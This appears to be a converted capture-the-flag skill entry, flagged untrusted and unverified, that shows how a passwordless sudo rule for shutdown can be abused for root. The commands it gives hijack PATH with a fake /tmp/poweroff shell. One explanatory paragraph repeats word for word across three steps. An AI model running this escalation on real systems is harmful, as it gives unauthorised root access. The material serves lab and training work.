---
id: challenge-sudo-shutdown-poweroff-privilege-escalation-8dbf68
name: sudo shutdown poweroff privilege escalation
description: If we can execute "shutdown" command as root, we can gain access to privileges by overwriting the path of "poweroff".
category: pwn
triggers: [sudo shutdown poweroff privilege escalation, general, unknown, sudo, shutdown, poweroff, privilege, escalation]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-d3fcb6dd2006
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo shutdown poweroff privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-d3fcb6dd2006.json` (`TECH-705B4FFBF8E2919D`)
**Source validation:** `imported`

## When to use

- sudo shutdown poweroff privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute "shutdown" command as root, we can gain access to privileges by overwriting the path of "poweroff".

```bash
sudo -l

(ALL) NOPASS: /usr/sbin/shutdown
```

### 2. Exploitation

First create /tmp/poweroff binary which invoke a shell. Then change permissions of the file and add "/tmp" folder to PATH. Now execute "shutdown" as root. /tmp/poweroff is executed and spawn a root shell.

```bash
echo /bin/sh > /tmp/poweroff
# or
echo /bin/bash > /tmp/poweroff
```

### 3. Exploitation (command 2)

First create /tmp/poweroff binary which invoke a shell. Then change permissions of the file and add "/tmp" folder to PATH. Now execute "shutdown" as root. /tmp/poweroff is executed and spawn a root shell.

```bash
chmod +x /tmp/poweroff
export PATH=/tmp:$PATH
```

### 4. Exploitation (command 3)

First create /tmp/poweroff binary which invoke a shell. Then change permissions of the file and add "/tmp" folder to PATH. Now execute "shutdown" as root. /tmp/poweroff is executed and spawn a root shell.

```bash
# Some SUID command
sudo /usr/sbin/shutdown

# Then you are root user
root>
```

## Placeholders to review

`ALL`, `NOPASS`, `SUID`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
